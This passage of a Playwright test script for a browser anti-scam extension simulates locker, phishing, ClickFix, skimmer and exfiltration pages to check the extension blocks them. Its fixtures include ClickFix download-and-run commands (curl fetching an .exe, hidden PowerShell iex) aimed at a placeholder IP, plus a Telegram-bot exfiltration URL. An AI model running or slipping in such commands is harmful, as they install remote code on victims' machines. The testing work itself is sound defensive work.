#!/usr/bin/env node
// ── tools/e2e-page-protections.mjs ───────────────────────────────────────────────
// Real-Chromium test (4.6.0) for the new page-level protections — behaviour only a browser shows:
//   blockDialogSpam (browser-locker, 5.1.5: a sign → the red warning page): keyboard lock refused; fullscreen re-entry refused after the
//     user left fullscreen (video player excepted) — also when the page stops fullscreenchange in the window
//     capture phase (5.0.8, C47); "Leave site?" only after typing; back-button trap skipped
//     (to the previous website, or about:blank when there is none) — and nothing kept between pages;
//   blockNotificationPrompts: a prompt without a click is answered "default" and logged; with a click it is not;
//   warnPasswordForms: a password form to another site is held and the in-page dialog decides (Esc = nothing
//     sent, Continue = sent); a same-site form and a form without a password go straight through; form.submit()
//     is caught too;
//   blockExfilMessagingBots: a fetch to a Telegram bot from a page is blocked and the tab shows the red warning
//     with the channel; its "Go back" leaves the site (previous website, not the phishing site's own pages);
//   blockClickFix / warnPaymentSkimmer (5.0.7, C47): the red warning opens — also when the page registered a
//     window-capture listener that stops the scriptlet's event (the bridges listen on window, first).
// Test hosts are mapped to a local server (--host-resolver-rules); levels, messages, protection keys and the
// channel come from the extension's own modules.
//
// Usage:  node e2e-page-protections.mjs --extension ../3P-Matrix [--chromium <path>]
// Exit:   0 = all pass · 1 = a case failed · 2 = did not run (C38)
// ─────────────────────────────────────────────────────────────────────────────

import { createServer } from "node:http";
import { existsSync, readFileSync } from "node:fs";
import { resolve, join } from "node:path";
import { pathToFileURL } from "node:url";

// ── Settings (one place) ─────────────────────────────────────────────────────
const EXIT = Object.freeze({ OK: 0, FAILED: 1, DID_NOT_RUN: 2 });
const LOCAL_ADDRESS = "127.0.0.1";
const HOST_A = "shop-a.test";                       // the page under test (registered domain shop-a.test)
const HOST_B = "collector-b.test";                  // "another site" (registered domain collector-b.test)
const HOST_PREV = "previous-c.test";                // the website visited before the page under test
const SW_SETTLE_MS = 1500;                          // first rule/script apply after install
const APPLY_SETTLE_MS = 1500;                       // a level/protection change re-registers scripts
const SETTLE_MS = 500;                              // 5.2.1: a click handler and its dialog have run
const SLOW_REPLY_MS = 5500;                         // 5.2.1: > Chrome's ~5 s user-activation window (no time limit now)
const NOTICE_WAIT_MS = 1000;                        // 5.2.1: a blocked dialog's notice has reached the top page
const HUMAN_ANSWER_MS = 700;                        // 5.2.1: a person takes this long to answer a popup — answering at
                                                    // once would make 3 popups inside the 1 s loop window (a scam loop)
const HOLD_CHECK_MS = 1500;                         // a held form must NOT have navigated within this time
const NAV_TIMEOUT_MS = 10000;
const POLL_STEP_MS = 200;                            // 5.1.5: polling the tab address for the warning page
const PUSHED_ENTRIES = 5;                           // fake history entries the trap page adds without a click
const DIALOG_ENTRIES = 1;                            // a site's own dialog entry (cookie banner), added on load without a click (5.0.4)
const DIALOG_CLOSE = Object.freeze({ HISTORY: "history", NAVIGATION: "navigation" });   // the two ways a page steps back itself
const TELEGRAM_FETCH = "https://api.telegram.org/bot123:abc/sendMessage";   // a phishing kit's call (never sent)
const PASSWORD = "e2e-secret";
// Next version (owner 2026-12-08): a fake password field (a text field shown as dots by CSS), and wallet recovery phrases.
const MASKED_CSS = "<style>.pw{-webkit-text-security:disc}</style>";
const PHRASE_12 = "abandon ability able about above absent absorb abstract absurd abuse access accident";
const SENTENCE_12 = "please send me the report about our meeting before friday or monday morning";
const CLICKFIX_PAYLOAD_CMD = "cmd /c curl -s -o %TEMP%\\u.exe https://198.51.100.7/u.exe && %TEMP%\\u.exe";   // 6.1.1 STRONG
const CLICKFIX_PAYLOAD = "powershell -w hidden -nop -c \"iex (irm http://198.51.100.7/a)\"";   // a STRONG pattern
const FAKE_PIXEL_PATH = "/fbevents.js";             // Facebook Pixel loader name, served from a non-Facebook host
// Event names the MAIN-world scriptlets dispatch — read from the shipped files, never retyped here (C39a).
const SCRIPT_EVENT = Object.freeze({ CLICKFIX: ["security/scam-guard-page.js", "CLICKFIX_BLOCKED_EVENT"],
                                     SKIMMER:  ["security/sec-skimmer-warn.js", "SKIMMER_BLOCKED_EVENT"] });
const LOG_MARK = "[3PMCF]";

function arg(name) { const i = process.argv.indexOf(`--${name}`); return i === -1 ? null : process.argv[i + 1]; }
function didNotRun(msg) { console.error(`e2e-page-protections: DID NOT RUN — ${msg}`); process.exit(EXIT.DID_NOT_RUN); }
function sleep(ms) { return new Promise((r) => setTimeout(r, ms)); }

const ext = arg("extension");
if (!ext || !existsSync(join(ext, "manifest.json"))) didNotRun("missing or invalid --extension <folder>");
const EXT = resolve(ext);
let chromium, C, M, P, X;
try { ({ chromium } = await import("playwright")); } catch { didNotRun("the playwright package is not installed"); }
try {
  C = await import(pathToFileURL(join(EXT, "data/constants.js")).href);
  M = await import(pathToFileURL(join(EXT, "data/message-types.js")).href);
  P = await import(pathToFileURL(join(EXT, "data/protections.js")).href);
  X = await import(pathToFileURL(join(EXT, "data/exfil-channels.js")).href);
} catch (e) { didNotRun(`cannot import extension modules: ${e.message}`); }
function scriptConst([file, name]) {
  const m = readFileSync(join(EXT, file), "utf8").match(new RegExp(`const ${name} = '([^']+)'`));
  if (!m) didNotRun(`${name} not found in ${file}`);
  return m[1];
}
const EVENT = Object.freeze({ CLICKFIX: scriptConst(SCRIPT_EVENT.CLICKFIX), SKIMMER: scriptConst(SCRIPT_EVENT.SKIMMER) });
// 5.2.1 — the per-press dialog budget and the notice title, read from the shipped files (C39a).
function shippedMatch(file, re, what) {
  const m = readFileSync(join(EXT, file), "utf8").match(re);
  if (!m) didNotRun(`${what} not found in ${file}`);
  return m[1];
}
const DIALOGS_PER_PRESS = Number(shippedMatch("security/scam-guard-page.js", /const DIALOGS_PER_PRESS = (\d+);/, "DIALOGS_PER_PRESS"));
const NOTICE_TITLE = shippedMatch("security/scam-guard-bridge.js", /title: '([^']+)'/, "the notice title");
const CLICK_NOTICE_TITLE = shippedMatch("security/scam-guard-bridge.js", /title: '(Click ignored)'/, "the click-ignored notice title");
const APPEAR_GUARD_MS = Number(shippedMatch("security/scam-guard-bridge.js", /const APPEAR_GUARD_MS = (\d+);/, "APPEAR_GUARD_MS"));
const ALLOW_AT = Object.freeze({ x: 200, y: 140 });   // inside the /allow button
const MOVE_AWAY_PX = 30;                              // a real mouse move before the second try
// A hostile page: stops the scriptlet's event in the window capture phase before anything later can see it.
const STOP_EVENT = (ev) => `addEventListener(${JSON.stringify(ev)}, (e) => e.stopImmediatePropagation(), true);`;

// ── Test pages (one server, routed by path; built once the port is known) ──
function buildPages(port) {
  const other = (path) => `http://${HOST_B}:${port}${path}`;
  return Object.freeze({
  "/plain": "<!doctype html><title>plain</title><p>plain page",
  "/locker": `<!doctype html><title>locker</title>
    <input id="t"><button id="fs">fullscreen</button><div id="player"><video src="/clip.mp4"></video><button id="vfs">video fs</button></div>
    <script>
      document.getElementById("fs").onclick = () => document.documentElement.requestFullscreen().then(() => window.__fs = "in", (e) => window.__fs = e.message);
      document.getElementById("vfs").onclick = () => document.getElementById("player").requestFullscreen().then(() => window.__vfs = "in", (e) => window.__vfs = e.message);
    </script>`,
  "/locker-hostile": `<!doctype html><title>locker</title><button id="fs">fullscreen</button>
    <script>
      addEventListener("fullscreenchange", (e) => e.stopImmediatePropagation(), true);   // hides "the user left fullscreen"
      document.getElementById("fs").onclick = () => document.documentElement.requestFullscreen().then(() => window.__fs = "in", (e) => window.__fs = e.message);
    </script>`,
  "/leave": `<!doctype html><title>leave</title><input id="t"><button id="b">click</button>
    <script>window.onbeforeunload = () => "Changes you made may not be saved";</script>`,
  // 5.1.5 — a fake "your computer is infected" page: "Leave site?" armed, then a dialog loop (a support-scam sign).
  "/support-scam": `<!doctype html><title>infected</title><button id="b">click</button>
    <script>window.onbeforeunload = () => "Do not leave";
      document.getElementById("b").onclick = () => { for (let i = 0; i < 5; i++) alert("Your computer is infected! Call now"); };</script>`,
  // 5.2.1 (user report: a pharmacy's logout confirm was answered Cancel silently) — a confirm the person asks for with a
  // click is SHOWN and its answer reaches the page; one asked for by nobody (a timer) stays blocked.
  "/ask-confirm": `<!doctype html><meta charset="utf-8"><title>logout</title><button id="b">Se déconnecter</button>
    <script>window.answers = [];
      document.getElementById("b").onclick = () => { window.answers.push(confirm("Confirmez-vous la déconnexion ?")); };
      setTimeout(() => { window.unasked = confirm("Unasked confirm"); }, 300);</script>`,
  // 5.1.9 — GitHub's editor: one "discard changes?" confirm per click; a person clicks slower than the loop window.
  // 5.2.1 (owner): up to DIALOGS_PER_PRESS dialogs per press — one more from the same click is blocked;
  // no time limit — a confirm after a slow reply (past the activation window) is still shown.
  "/ask-more": `<!doctype html><title>more</title><button id="b">more</button>
    <script>window.answers = [];
      document.getElementById("b").onclick = () => { for (let i = 0; i <= ${DIALOGS_PER_PRESS}; i++) window.answers.push(confirm("Step " + i)); };</script>`,
  "/ask-late": `<!doctype html><title>late</title><button id="b">late</button>
    <script>document.getElementById("b").onclick = () => setTimeout(() => { window.late = confirm("After a slow reply"); }, ${SLOW_REPLY_MS});</script>`,
  // 5.2.1 — a blocked dialog in a frame: the notice appears in the TOP page (a frame always relays through the service
  // worker, whatever its origin; a same-site frame, because level 3 blocks another site's frame outright).
  "/frame-dialog": `<!doctype html><title>frame host</title><iframe src="/frame-unasked"></iframe>`,
  "/frame-unasked": `<!doctype html><title>frame</title><script>setTimeout(() => { window.unasked = confirm("From a frame"); }, 300);</script>`,
  "/slow-dialogs": `<!doctype html><title>editor</title><button id="b">cancel</button>
    <script>document.getElementById("b").onclick = () => { confirm("Discard your changes?"); };</script>`,
  "/trap": `<!doctype html><title>trap</title><p>trap
    <script>for (let i = 0; i < ${PUSHED_ENTRIES}; i++) history.pushState({ i }, "", "#t" + i);
      addEventListener("popstate", () => history.pushState({}, "", "#again"));</script>`,
  // 5.0.4 — real site pattern (euroingro.com cookie banner): the dialog adds a history entry on load (no click) so
  // Back closes it; closing it with a click makes the PAGE step back to remove that entry. ?n = entries added,
  // ?via = history.back() or navigation.back().
  "/dialog": `<!doctype html><title>dialog</title><button id="close">close dialog</button>
    <script>const q = new URLSearchParams(location.search), n = +q.get("n");
      for (let i = 0; i < n; i++) history.pushState({ modal: i }, "");
      document.getElementById("close").onclick = () => q.get("via") === "${DIALOG_CLOSE.NAVIGATION}" ? navigation.back() : history.back();</script>`,
  // The page asks on load, by itself (no click) — page.evaluate() cannot test that: Playwright runs it as a click.
  "/notify": `<!doctype html><title>notify</title><button id="b">bell</button>
    <script>Notification.requestPermission().then((r) => window.__onLoad = r);
      document.getElementById("b").onclick = () => Notification.requestPermission().then((r) => window.__clicked = r);</script>`,
  "/form-other": `<!doctype html><title>login</title><form id="f" method="post" action="${other("/collect")}">
    <input name="u" value="me"><input id="pw" type="password" name="p"><button id="go">Sign in</button></form>`,
  // 5.1.5 (user report, Ziggo GO): a single-page app signs in with its own submit handler, which removes the form at
  // once, and re-renders right after the click. Its handler must run and nothing may be re-sent afterwards. Known
  // limit: the original error needs a SLOW answer from the service worker (asleep); in the lab it answers within a
  // millisecond, so the 5.1.3 code passes this case too — it guards the same-host pass-through, not the timing.
  "/form-spa": `<!doctype html><title>login</title><form id="f" action=""><input id="pw" type="password">
    <button id="go">Sign in</button></form><p id="state">start</p>
    <script>document.getElementById("f").addEventListener("submit", (e) => { e.preventDefault();
      window.handledAt = performance.now(); document.getElementById("f").remove();
      document.getElementById("state").textContent = "signed-in"; });
      document.getElementById("go").addEventListener("click", () => setTimeout(() => {   // re-render, as SPAs do
        const f = document.getElementById("f"); if (f) f.replaceWith(f.cloneNode(true)); }, 0));</script>`,
  "/form-masked": `<!doctype html><title>login</title>${MASKED_CSS}<form id="f" method="post" action="${other("/collect")}">
    <input name="u" value="me"><input id="pw" class="pw" name="p"><button id="go">Sign in</button></form>`,
  "/form-masked-programmatic": `<!doctype html><title>login</title>${MASKED_CSS}<form id="f" method="post" action="${other("/collect")}">
    <input class="pw" name="p" value="x"></form><button id="go">go</button>
    <script>document.getElementById("go").onclick = () => document.getElementById("f").submit();</script>`,
  "/wallet-paste": `<!doctype html><title>restore</title><textarea id="t"></textarea><button id="go">Restore</button>
    <script>document.getElementById("go").onclick = () => { const dt = new DataTransfer(); dt.setData("text/plain", ${JSON.stringify(PHRASE_12)});
      document.getElementById("t").dispatchEvent(new ClipboardEvent("paste", { clipboardData: dt, bubbles: true, cancelable: true })); };</script>`,
  "/wallet-boxes": `<!doctype html><title>restore</title><form>${Array.from({ length: 12 }, (_, i) => `<input id="w${i}">`).join("")}</form>
    <button id="go">Restore</button>
    <script>document.getElementById("go").onclick = () => { const words = ${JSON.stringify(PHRASE_12)}.split(" ");
      words.forEach((w, i) => { const f = document.getElementById("w" + i); f.value = w; f.dispatchEvent(new Event("change", { bubbles: true })); }); };</script>`,
  // Next version — blockDoubleClickjacking: a button that counts the clicks that reach the page.
  "/allow": `<!doctype html><title>consent</title><button id="allow" style="position:fixed;left:100px;top:100px;width:200px;height:80px" onclick="window.__clicks=(window.__clicks||0)+1">Allow</button>`,
  "/paste-card": `<!doctype html><title>chat</title><textarea id="t"></textarea><button id="go">Paste</button>
    <script>document.getElementById("go").onclick = () => { const dt = new DataTransfer(); dt.setData("text/plain", "4111 1111 1111 1111");
      document.getElementById("t").dispatchEvent(new ClipboardEvent("paste", { clipboardData: dt, bubbles: true, cancelable: true })); };</script>`,
  "/paste-key": `<!doctype html><title>chat</title><div id="t" contenteditable="true"></div><button id="go">Paste</button>
    <script>document.getElementById("go").onclick = () => { const dt = new DataTransfer();
      dt.setData("text/plain", "-----BEGIN OPENSSH PRIVATE KEY-----\\nb3BlbnNzaC1rZXk\\n-----END OPENSSH PRIVATE KEY-----");
      document.getElementById("t").dispatchEvent(new ClipboardEvent("paste", { clipboardData: dt, bubbles: true, cancelable: true })); };</script>`,
  "/wallet-sentence": `<!doctype html><title>chat</title><textarea id="t"></textarea><button id="go">Send</button>
    <script>document.getElementById("go").onclick = () => { const dt = new DataTransfer(); dt.setData("text/plain", ${JSON.stringify(SENTENCE_12)});
      document.getElementById("t").dispatchEvent(new ClipboardEvent("paste", { clipboardData: dt, bubbles: true, cancelable: true })); };</script>`,
  "/form-same": `<!doctype html><title>login</title><form method="post" action="/done">
    <input id="pw" type="password" name="p"><button id="go">Sign in</button></form>`,
  "/form-nopw": `<!doctype html><title>search</title><form action="${other("/search")}"><input id="q" name="q"><button id="go">Search</button></form>`,
  "/form-programmatic": `<!doctype html><title>login</title><form id="f" method="post" action="${other("/collect")}">
    <input type="password" name="p" value="x"></form><button id="go">go</button>
    <script>document.getElementById("go").onclick = () => document.getElementById("f").submit();</script>`,
  "/clickfix": `<!doctype html><title>verify</title><button id="go">I am human</button>
    <script>document.getElementById("go").onclick = () => navigator.clipboard.writeText(${JSON.stringify(CLICKFIX_PAYLOAD)}).catch(() => {});</script>`,
  // 6.1.1 — a newer command shape (cmd /c curl … .exe), the lure page (steps shown after the fake checkbox, no copy at
  // all — as when another blocker swallowed the write) and a help page naming Win+R and Ctrl+V without a fake check.
  "/clickfix-cmdcurl": `<!doctype html><title>verify</title><button id="go">I am human</button>
    <script>document.getElementById("go").onclick = () => navigator.clipboard.writeText(${JSON.stringify(CLICKFIX_PAYLOAD_CMD)}).catch(() => {});</script>`,
  "/clickfix-lure": `<!doctype html><title>Just a moment</title><button id="go">I'm not a robot</button><div id="s"></div>
    <script>document.getElementById("go").onclick = () => setTimeout(() => { document.getElementById("s").textContent =
      "Verification steps: 1. Press Windows + R 2. Press CTRL + V 3. Press Enter. reCAPTCHA Verification ID: 4471"; }, 50);</script>`,
  "/clickfix-help": `<!doctype html><title>Windows tips</title><button id="go">Show tip</button>
    <p>Open the Run dialog with Win + R, type notepad and press Enter. Paste text with Ctrl + V.</p>`,
  "/clickfix-hostile": `<!doctype html><title>verify</title><button id="go">I am human</button>
    <script>${STOP_EVENT(EVENT.CLICKFIX)}
      document.getElementById("go").onclick = () => navigator.clipboard.writeText(${JSON.stringify(CLICKFIX_PAYLOAD)}).catch(() => {});</script>`,
  // next version (owner 2026-12-07): the copy routes the guard used to miss — the page's own copy listener filling the
  // clipboard (setData), a selected hidden textarea copied with execCommand('copy'), and a tiny see-through blank frame
  // given focus (tested in Chrome 158: a hidden frame copies nothing; a focused tiny one copies the command — one made in
  // the same click needs a short pause first — without it, or at 1 ms now and then, Chrome copies nothing; 50 ms is reliable).
  "/clickfix-setdata": `<!doctype html><title>verify</title><button id="go">I am human</button>
    <script>document.addEventListener("copy", (e) => { e.clipboardData.setData("text/plain", ${JSON.stringify(CLICKFIX_PAYLOAD)}); e.preventDefault(); });
      document.getElementById("go").onclick = () => document.execCommand("copy");</script>`,
  "/clickfix-textarea": `<!doctype html><title>verify</title><button id="go">I am human</button>
    <script>document.getElementById("go").onclick = () => { const t = document.createElement("textarea");
      t.value = ${JSON.stringify(CLICKFIX_PAYLOAD)}; t.style.cssText = "position:fixed;left:-9999px"; document.body.append(t); t.select(); document.execCommand("copy"); };</script>`,
  "/clickfix-blankframe": `<!doctype html><title>verify</title><button id="go">I am human</button>
    <script>document.getElementById("go").onclick = () => { const f = document.createElement("iframe"); f.style.cssText = "width:2px;height:2px;opacity:0"; document.body.append(f);
      const d = f.contentDocument; setTimeout(() => { const t = d.createElement("textarea"); t.value = ${JSON.stringify(CLICKFIX_PAYLOAD)}; d.body.append(t);
      f.contentWindow.focus(); t.focus(); t.select(); d.execCommand("copy"); }, 50); };</script>`,
  "/clickfix-blankframe-later": `<!doctype html><title>verify</title><iframe id="f" style="width:2px;height:2px;opacity:0"></iframe><button id="go">I am human</button>
    <script>document.getElementById("go").onclick = () => { const d = window[0].document; const t = d.createElement("textarea");
      t.value = ${JSON.stringify(CLICKFIX_PAYLOAD)}; d.body.append(t); window[0].focus(); t.focus(); t.select(); d.execCommand("copy"); };</script>`,
  "/checkout": `<!doctype html><title>checkout</title><script src="${other(FAKE_PIXEL_PATH)}"></script><p>pay`,
  "/checkout-hostile": `<!doctype html><title>checkout</title><script>${STOP_EVENT(EVENT.SKIMMER)}</script>
    <script src="${other(FAKE_PIXEL_PATH)}"></script><p>pay`,
  "/exfil": `<!doctype html><title>exfil</title><button id="go">send</button>
    <script>document.getElementById("go").onclick = () => fetch(${JSON.stringify(TELEGRAM_FETCH)}, { method: "POST", body: "pw=x" }).catch(() => {});</script>`
  });
}
let PAGES = {};
const server = createServer((req, res) => {
  const path = req.url.split(/[?#]/)[0];
  if (path === FAKE_PIXEL_PATH) { res.writeHead(200, { "content-type": "text/javascript" }); res.end("/* fake pixel */"); return; }
  res.writeHead(200, { "content-type": "text/html" });
  res.end(PAGES[path] || "<!doctype html><title>other</title><p>" + path);
});
await new Promise((r) => server.listen(0, LOCAL_ADDRESS, r));
const PORT = server.address().port;
PAGES = buildPages(PORT);
const url = (host, path) => `http://${host}:${PORT}${path}`;

let ctx = null, failed = 0;
function ok(name, cond, info) {
  if (!cond) failed++;
  console.log(`${cond ? "PASS" : "FAIL"} ${name}${cond ? "" : "  " + JSON.stringify(info)}`);
}

try {
  ctx = await chromium.launchPersistentContext("", {
    headless: false, executablePath: arg("chromium") || undefined,
    args: ["--headless=new", `--disable-extensions-except=${EXT}`, `--load-extension=${EXT}`,
           `--host-resolver-rules=MAP ${HOST_A} ${LOCAL_ADDRESS}, MAP ${HOST_B} ${LOCAL_ADDRESS}, MAP ${HOST_PREV} ${LOCAL_ADDRESS}`,
           // Keyboard lock and notifications exist only in secure contexts; the local test server is plain HTTP.
           `--unsafely-treat-insecure-origin-as-secure=${[HOST_A, HOST_B, HOST_PREV].map((h) => url(h, "")).join(",")}`]
  });
  let [sw] = ctx.serviceWorkers();
  if (!sw) sw = await ctx.waitForEvent("serviceworker");
  const extId = new URL(sw.url()).host;
  await sleep(SW_SETTLE_MS);
  const ctl = await ctx.newPage(); await ctl.goto(`chrome-extension://${extId}/ui/protections.html`);
  const send = (msg) => ctl.evaluate((m) => chrome.runtime.sendMessage(m), msg);
  // The ordinary site warning would interrupt these flows (test hosts score as unknown sites): off here.
  // 5.1.3: the suspicious-site warning has no switch of its own any more (part of Scam protection, which these
  // cases need); it stays on — opening a test page directly (no other site sent it) has not triggered it.
  await send({ type: M.MSG_SET_LEVEL, level: C.LEVEL.SMART });
  await sleep(APPLY_SETTLE_MS);

  // 5.2.1 — the "popup blocked" notice sits in a CLOSED shadow root: found through the DevTools DOM with pierce.
  async function noticeShown(p, title = NOTICE_TITLE) {
    const cdp = await p.context().newCDPSession(p);
    try {
      const { root } = await cdp.send("DOM.getDocument", { depth: -1, pierce: true });
      const stack = [root];
      while (stack.length) {
        const n = stack.pop();
        if (n.nodeType === 3 && n.nodeValue === title) return true;
        for (const k of [n.children, n.shadowRoots]) if (k) stack.push(...k);   // top document only, never a frame's
      }
      return false;
    } finally { await cdp.detach().catch(() => {}); }
  }

  async function open(host, path) {
    const pg = await ctx.newPage();
    pg.logs = [];
    pg.on("console", (m) => pg.logs.push(m.text()));
    await pg.goto(url(host, path));
    return pg;
  }

  // 5.1.5 (owner): a support-scam sign sends the tab to the red warning page (reason browserLocker).
  const LOCKER_REASON = (await import(pathToFileURL(join(EXT, "data/page-scam-reasons.js")).href)).PAGE_SCAM_KIND.BROWSER_LOCKER;
  async function lockerWarned(p) {
    for (let t = 0; t < NAV_TIMEOUT_MS; t += POLL_STEP_MS) {
      try { const u = new URL(p.url()); if (u.pathname.endsWith(C.WARNING_PAGE.split("/").pop()) && u.searchParams.get(C.WARNING_REASON_PARAM) === LOCKER_REASON) return true; }
      catch { /* not yet */ }
      await sleep(POLL_STEP_MS);
    }
    return false;
  }

  // ── blockDialogSpam: keyboard lock ──
  let pg = await open(HOST_A, "/locker");
  const kl = await pg.evaluate(() => navigator.keyboard.lock().then(() => "locked", (e) => e.message));
  ok("browser-locker: keyboard lock refused by 3P Matrix", /3P Matrix/.test(kl), kl);
  ok("5.1.5: …and the page goes to the red warning page (support-scam sign)", await lockerWarned(pg), pg.url());
  await pg.close();

  // ── blockDialogSpam: fullscreen re-entry ──
  // Enter, leave, enter again; returns [first, again] — the page's own result strings.
  async function fullscreenTwice(p) {
    await p.click("#fs"); await p.waitForFunction(() => window.__fs, null, { timeout: NAV_TIMEOUT_MS });
    const first = await p.evaluate(() => window.__fs);
    await p.evaluate(() => document.exitFullscreen());
    await p.waitForFunction(() => !document.fullscreenElement);
    await p.evaluate(() => { window.__fs = undefined; });
    await p.click("#fs");
    // 5.1.5: the refusal is a support-scam sign — the tab may already be on the warning page (LEFT_PAGE) before the
    // page's own result can be read.
    const again = await p.waitForFunction(() => window.__fs, null, { timeout: NAV_TIMEOUT_MS })
      .then(() => p.evaluate(() => window.__fs)).catch(() => LEFT_PAGE);
    return [first, again];
  }
  const LEFT_PAGE = "(left for the warning page)";
  const refusedOrLeft = (r) => /3P Matrix/.test(r) || r === LEFT_PAGE;
  pg = await open(HOST_A, "/locker");                                      // a video player first: always allowed
  await pg.click("#vfs"); await pg.waitForFunction(() => window.__vfs, null, { timeout: NAV_TIMEOUT_MS });
  ok("browser-locker: a video player may still go fullscreen", (await pg.evaluate(() => window.__vfs)) === "in", await pg.evaluate(() => window.__vfs));
  await pg.close();
  pg = await open(HOST_A, "/locker");
  const [first, again] = await fullscreenTwice(pg);
  ok("browser-locker: fullscreen allowed the first time", first === "in", first);
  ok("browser-locker: fullscreen re-entry after leaving it is refused", refusedOrLeft(again), again);
  ok("5.1.5: …and the page goes to the red warning page", await lockerWarned(pg), pg.url());
  await pg.close();
  {
    const hp = await open(HOST_A, "/locker-hostile");
    const [, hostileAgain] = await fullscreenTwice(hp);
    ok("browser-locker: re-entry refused even when the page stops fullscreenchange (C47)", refusedOrLeft(hostileAgain), hostileAgain);
    await hp.close();
  }

  // ── 5.1.5: a support-scam page with "Leave site?" armed and a dialog loop ──
  {
    const sp = await open(HOST_A, "/support-scam");
    let prompted = false;
    let alerts = 0;
    sp.on("dialog", (d) => { if (d.type() === "beforeunload") prompted = true; if (d.type() === "alert") alerts++; d.dismiss().catch(() => {}); });
    await sp.click("#b");                                                  // sticky activation + the dialog loop
    ok("5.1.5: a dialog loop sends the page to the warning page, its \"Leave site?\" does not stop it",
       (await lockerWarned(sp)) && !prompted, { url: sp.url(), prompted });
    ok(`5.2.1: …the loop started by ONE click shows ${DIALOGS_PER_PRESS} dialogs at most, the rest are blocked`,
       alerts === DIALOGS_PER_PRESS, { alerts });
    await sp.close();
  }

  // ── 5.2.1: a confirm the person asked for (a click) is shown; an unasked one stays blocked ──
  {
    const UNASKED_WAIT_MS = 800;                      // > the page's 300 ms timer
    const ac = await open(HOST_A, "/ask-confirm");
    const shown = [];
    ac.on("dialog", (d) => { shown.push(d.message()); d.accept().catch(() => {}); });
    await sleep(UNASKED_WAIT_MS);
    const unasked = await ac.evaluate(() => window.unasked);
    ok("5.2.1: a confirm nobody asked for (a timer) is still blocked — answered Cancel, never shown",
       unasked === false && !shown.includes("Unasked confirm"), { unasked, shown });
    ok("5.2.1: …and the page shows the \"popup blocked\" notice", await noticeShown(ac), {});
    await ac.click("#b");
    await sleep(SETTLE_MS);
    const answers = await ac.evaluate(() => window.answers);
    ok("5.2.1: a confirm after the person's click is shown and its answer (OK) reaches the page",
       shown.includes("Confirmez-vous la déconnexion ?") && answers.length === 1 && answers[0] === true, { shown, answers });
    await ac.click("#b");
    await sleep(SETTLE_MS);
    ok("5.2.1: …and again on the next click (the budget refills per press)", (await ac.evaluate(() => window.answers)).join() === "true,true",
       await ac.evaluate(() => window.answers));
    ok("5.2.1: …the page stays (no warning page)", ac.url() === url(HOST_A, "/ask-confirm"), ac.url());
    await ac.close();
  }

  // ── 5.2.1 (owner): budget per press, no time limit, notice from a frame ──
  {
    const mp = await open(HOST_A, "/ask-more");
    const shown = [];
    mp.on("dialog", (d) => { shown.push(d.message()); setTimeout(() => d.accept().catch(() => {}), HUMAN_ANSWER_MS); });
    await mp.click("#b");
    await sleep(DIALOGS_PER_PRESS * HUMAN_ANSWER_MS + SETTLE_MS);
    const answers = await mp.evaluate(() => window.answers);
    ok(`5.2.1: one click shows ${DIALOGS_PER_PRESS} dialogs; one more from the same click is blocked (Cancel)`,
       shown.length === DIALOGS_PER_PRESS && answers.length === DIALOGS_PER_PRESS + 1 && answers[DIALOGS_PER_PRESS] === false,
       { shown, answers });
    ok("5.2.1: …and the notice says a popup was blocked", await noticeShown(mp), {});
    await mp.close();

    const lp = await open(HOST_A, "/ask-late");
    const lateShown = [];
    lp.on("dialog", (d) => { lateShown.push(d.message()); d.accept().catch(() => {}); });
    await lp.click("#b");
    await sleep(SLOW_REPLY_MS + SETTLE_MS);
    ok("5.2.1: a confirm after a slow reply (past the activation window) is still shown",
       (await lp.evaluate(() => window.late)) === true && lateShown.length === 1, { lateShown });
    await lp.close();

    const fp = await open(HOST_A, "/frame-dialog");
    fp.on("dialog", (d) => d.dismiss().catch(() => {}));
    await sleep(NOTICE_WAIT_MS);
    ok("5.2.1: a dialog blocked in a frame shows the notice in the TOP page", await noticeShown(fp), {});
    await fp.close();
  }

  // ── 5.1.9: dialogs spread over time (a person clicking Cancel) are not a loop ──
  {
    const SLOW_CLICK_GAP_MS = 700;                    // 3 clicks span 1.4 s > the page's 1 s loop window
    const SLOW_CLICKS = 3;
    const sd = await open(HOST_A, "/slow-dialogs");
    for (let i = 0; i < SLOW_CLICKS; i++) { await sd.click("#b"); await sleep(SLOW_CLICK_GAP_MS); }
    await sleep(SLOW_CLICK_GAP_MS);
    ok("5.1.9: three dialogs a person clicks over time stay on the page (no warning page)",
       sd.url() === url(HOST_A, "/slow-dialogs"), sd.url());
    await sd.close();
  }

  // ── blockDialogSpam: "Leave site?" on an ordinary page (5.1.5: untouched until a scam sign) ──
  async function leavePrompted(type) {
    const p = await open(HOST_A, "/leave");
    await p.click("#b");                                                   // sticky activation, as on a scam page
    if (type) await p.type("#t", "unsaved");
    let prompted = false;
    p.on("dialog", (d) => { prompted = d.type() === "beforeunload"; d.accept().catch(() => {}); });
    await p.close({ runBeforeUnload: true });
    await sleep(APPLY_SETTLE_MS);
    return prompted;
  }
  // 5.1.3: blockRedirectsDialogs sandboxes FRAMES only — before, the top page was sandboxed too (without allow-modals),
  // which made Chrome suppress every "Leave site?" prompt. 5.2.1 (owner): the frames block runs at levels 4–5 only;
  // these cases run at level 3 and check the site's own prompt survives Scam protection there.
  ok("5.1.5: an ordinary page keeps its own \"Leave site?\" (no scam sign), typed or not", await leavePrompted(false));
  ok("level 3: \"Leave site?\" still shown after typing (unsaved changes)", await leavePrompted(true));

  // ── blockDialogSpam: back-button trap ──
  pg = await open(HOST_PREV, "/plain");
  await pg.goto(url(HOST_A, "/trap"));
  await pg.goBack().catch(() => {});
  await pg.waitForURL((u) => u.host.startsWith(HOST_PREV), { timeout: NAV_TIMEOUT_MS }).catch(() => {});
  ok("browser-locker: one Back press leaves the trap page to the previous website", new URL(pg.url()).host.startsWith(HOST_PREV), pg.url());
  await pg.close();
  pg = await open(HOST_A, "/trap");                                         // no earlier entry in this tab
  await pg.goBack().catch(() => {});
  await pg.waitForURL((u) => u.href === "about:blank", { timeout: NAV_TIMEOUT_MS }).catch(() => {});
  ok("browser-locker: trap with nothing before it → about:blank", pg.url() === "about:blank", pg.url());
  await pg.close();
  pg = await open(HOST_A, "/plain");
  await pg.evaluate(() => { history.pushState({}, "", "#a"); });
  await pg.goto(url(HOST_B, "/plain"));
  await pg.goBack();
  ok("browser-locker: nothing carried to the next page (normal Back works)", new URL(pg.url()).host.startsWith(HOST_A), pg.url());
  await pg.close();

  // 5.0.4 — the PAGE stepping back (closing its own dialog) is not the user's Back press: stay on the page.
  async function closeDialog(n, via) {
    const p = await open(HOST_PREV, "/plain");
    await p.goto(url(HOST_A, `/dialog?n=${n}&via=${via}`));
    await p.click("#close"); await sleep(HOLD_CHECK_MS);
    return p;
  }
